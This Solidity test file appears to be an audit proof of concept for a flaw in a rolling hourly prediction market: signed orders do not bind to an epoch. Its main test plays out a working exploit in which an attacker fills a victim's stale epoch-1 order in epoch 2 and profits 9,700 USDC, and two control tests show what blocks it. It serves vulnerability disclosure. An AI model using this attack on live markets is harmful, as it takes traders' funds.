// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {SystemDeploy} from "./invariants/Base.sol";
import {IMarketController} from "../../src/Market/IMarketController.sol";

/// @title GEC-H1 PoC: signed orders do not commit to an epoch
/// @notice A resting order signed in epoch N (priced on epoch-N information) with an expiry past
///         the epoch boundary is filled in epoch N+1 on the epoch-(N+1) condition, so an attacker
///         can pick it off at a stale price.
contract GEC_H1_Test is SystemDeploy {
    bytes32 internal constant Q = keccak256("HOURLY_INDEX_UP");
    uint256 internal constant HOUR = 3600;
    uint256 internal constant YES = 1; // outcome bitmask 1 << 0
    uint256 internal constant NO = 2; // outcome bitmask 1 << 1

    uint256 internal constant SIZE = 10_000e6; // 10,000 tokens (1 token = 1 USDC unit at payout)
    uint256 internal constant STALE_PRICE = 9700; // 97% - fair late in epoch N, not in epoch N+1
    uint256 internal constant FUNDING = 20_000e6;

    uint256 internal victimPk = 0xA11CE;
    uint256 internal attackerPk = 0xBAD;
    uint256 internal matcherPk = 0x3A7C;
    address internal victim;
    address internal attacker;
    address internal matcher;

    uint256 internal start;

    function setUp() public {
        _deploySystem();
        victim = vm.addr(victimPk);
        attacker = vm.addr(attackerPk);
        matcher = vm.addr(matcherPk);

        vm.startPrank(owner);
        controller.setAuthorizedMatcher(matcher, true);
        controller.setAuthorizedMatcher(owner, true);
        controller.setFeeRate(0);
        controller.createMarket(Q, 2, 0, HOUR); // time-based rolling hourly market
        vm.stopPrank();

        assertEq(market.getEpochDuration(Q), HOUR);
        start = market.getEpochStartTime(Q, 1);

        _fund(victim);
        _fund(attacker);
    }

    function _fund(address u) internal {
        usdc.mint(u, FUNDING);
        vm.startPrank(u);
        usdc.approve(address(vault), FUNDING);
        vault.depositCollateral(FUNDING);
        vm.stopPrank();
    }

    function _order(address user, bool isBuy, uint256 price, uint256 nonce, uint256 expiration)
        internal
        pure
        returns (IMarketController.Order memory)
    {
        return IMarketController.Order({
            user: user,
            questionId: Q,
            outcome: YES,
            amount: SIZE,
            price: price,
            nonce: nonce,
            expiration: expiration,
            isBuyOrder: isBuy
        });
    }

    function _cond(uint256 epoch) internal view returns (bytes32) {
        return market.getConditionId(oracle, Q, 2, epoch);
    }

    /// @notice Attack: victim's epoch-1 order is filled on the epoch-2 condition; NO wins epoch 2.
    function test_GEC_H1_staleOrderFilledInNextEpoch() public {
        // --- Epoch 1, one minute before the end: YES is near certain, victim bids 97%
        vm.warp(start + HOUR - 60);
        assertEq(market.getCurrentEpoch(Q), 1);
        uint256 epoch1End = market.getEpochEndTime(Q, 1);

        // Ordinary GTC-style expiry: 24h, well past the epoch end
        IMarketController.Order memory vBuy = _order(victim, true, STALE_PRICE, 1, block.timestamp + 1 days);
        bytes memory vSig = _sign(victimPk, vBuy);
        assertGt(vBuy.expiration, epoch1End, "victim expiry extends past epoch-1 end");

        // --- Epoch boundary passes; epoch 2 is a fresh coin flip
        vm.warp(start + HOUR + 10);
        assertEq(market.getCurrentEpoch(Q), 2);

        // Attacker signs a crossing sell (holds no YES(2)) at the stale price
        IMarketController.Order memory aSell = _order(attacker, false, STALE_PRICE, 1, block.timestamp + 1 hours);
        bytes memory aSig = _sign(attackerPk, aSell);

        uint256 vBefore = vault.getAvailableBalance(victim);
        uint256 aBefore = vault.getAvailableBalance(attacker);

        // Honest matcher matches two valid crossing orders
        vm.prank(matcher);
        controller.executeOrderMatch(vBuy, aSell, vSig, aSig, SIZE);

        bytes32 c1 = _cond(1);
        bytes32 c2 = _cond(2);
        uint256 yes1 = positionTokens.getTokenId(c1, YES);
        uint256 yes2 = positionTokens.getTokenId(c2, YES);
        uint256 no2 = positionTokens.getTokenId(c2, NO);

        // IMPACT 1: the epoch-1 order settled on the epoch-2 condition
        assertEq(positionTokens.balanceOf(victim, yes1), 0, "victim got no epoch-1 YES");
        assertEq(positionTokens.balanceOf(victim, yes2), SIZE, "victim got epoch-2 YES");
        assertEq(positionTokens.balanceOf(attacker, no2), SIZE, "attacker got epoch-2 NO");
        assertEq(vault.getTotalLocked(c1), 0, "nothing locked under epoch-1 condition");
        assertEq(vault.getTotalLocked(c2), SIZE, "full set collateral locked under epoch-2 condition");

        uint256 victimPaid = vBefore - vault.getAvailableBalance(victim);
        uint256 attackerPaid = aBefore - vault.getAvailableBalance(attacker);
        assertEq(victimPaid, 9_700e6, "victim locked 9,700 USDC");
        assertEq(attackerPaid, 300e6, "attacker locked 300 USDC");

        // Fair price of YES(2) right after the boundary is ~50%: victim overpaid ~4,700 USDC in expectation
        uint256 fairCost = (SIZE * 5000) / 10000;
        emit log_named_decimal_uint("victim overpayment vs fair 50% price (USDC)", victimPaid - fairCost, 6);

        // --- Epoch 2 resolves NO (victim's side loses); move into epoch 3 and resolve epoch 2
        vm.warp(start + 2 * HOUR + 10);
        assertEq(market.getCurrentEpoch(Q), 3);
        vm.prank(oracle);
        resolver.resolveMarketEpoch(Q, 2, 2, _root(NO));
        assertTrue(resolver.getResolutionStatus(c2));

        bytes32[] memory proof = new bytes32[](0);
        vm.prank(attacker);
        uint256 payout = controller.claimWinnings(Q, 2, NO, proof);
        assertEq(payout, SIZE, "attacker paid 10,000 USDC");

        vm.prank(victim);
        vm.expectRevert(bytes("Invalid proof"));
        controller.claimWinnings(Q, 2, YES, proof);

        // Cash out to real USDC
        uint256 aFinal = vault.getAvailableBalance(attacker);
        uint256 vFinal = vault.getAvailableBalance(victim);
        vm.prank(attacker);
        vault.withdrawCollateral(aFinal);
        vm.prank(victim);
        vault.withdrawCollateral(vFinal);

        assertEq(usdc.balanceOf(attacker), FUNDING + 9_700e6, "attacker +9,700 USDC");
        assertEq(usdc.balanceOf(victim), FUNDING - 9_700e6, "victim -9,700 USDC");
        emit log_named_decimal_uint("attacker profit (USDC)", usdc.balanceOf(attacker) - FUNDING, 6);
        emit log_named_decimal_uint("victim loss (USDC)", FUNDING - usdc.balanceOf(victim), 6);
        assertEq(vault.getTotalLocked(c2), 0);
    }

    /// @notice Control A: the same order with expiration before the epoch-1 end cannot be filled in epoch 2.
    function test_control_expiryWithinEpochRejectedInNextEpoch() public {
        vm.warp(start + HOUR - 60);
        uint256 epoch1End = market.getEpochEndTime(Q, 1);
        IMarketController.Order memory vBuy = _order(victim, true, STALE_PRICE, 1, epoch1End - 1);
        bytes memory vSig = _sign(victimPk, vBuy);

        vm.warp(start + HOUR + 10);
        assertEq(market.getCurrentEpoch(Q), 2);
        IMarketController.Order memory aSell = _order(attacker, false, STALE_PRICE, 1, block.timestamp + 1 hours);
        bytes memory aSig = _sign(attackerPk, aSell);

        vm.prank(matcher);
        vm.expectRevert(bytes("Order expired"));
        controller.executeOrderMatch(vBuy, aSell, vSig, aSig, SIZE);
    }

    /// @notice Control B: matched inside epoch 1 the same order lands on the epoch-1 condition.
    function test_control_fillInsideEpochLandsOnEpochCondition() public {
        vm.warp(start + HOUR - 60);
        IMarketController.Order memory vBuy = _order(victim, true, STALE_PRICE, 1, block.timestamp + 1 days);
        bytes memory vSig = _sign(victimPk, vBuy);
        IMarketController.Order memory aSell = _order(attacker, false, STALE_PRICE, 1, block.timestamp + 1 hours);
        bytes memory aSig = _sign(attackerPk, aSell);

        vm.prank(matcher);
        controller.executeOrderMatch(vBuy, aSell, vSig, aSig, SIZE);

        assertEq(positionTokens.balanceOf(victim, positionTokens.getTokenId(_cond(1), YES)), SIZE);
        assertEq(positionTokens.balanceOf(victim, positionTokens.getTokenId(_cond(2), YES)), 0);
        assertEq(vault.getTotalLocked(_cond(1)), SIZE);
        assertEq(vault.getTotalLocked(_cond(2)), 0);
    }
}
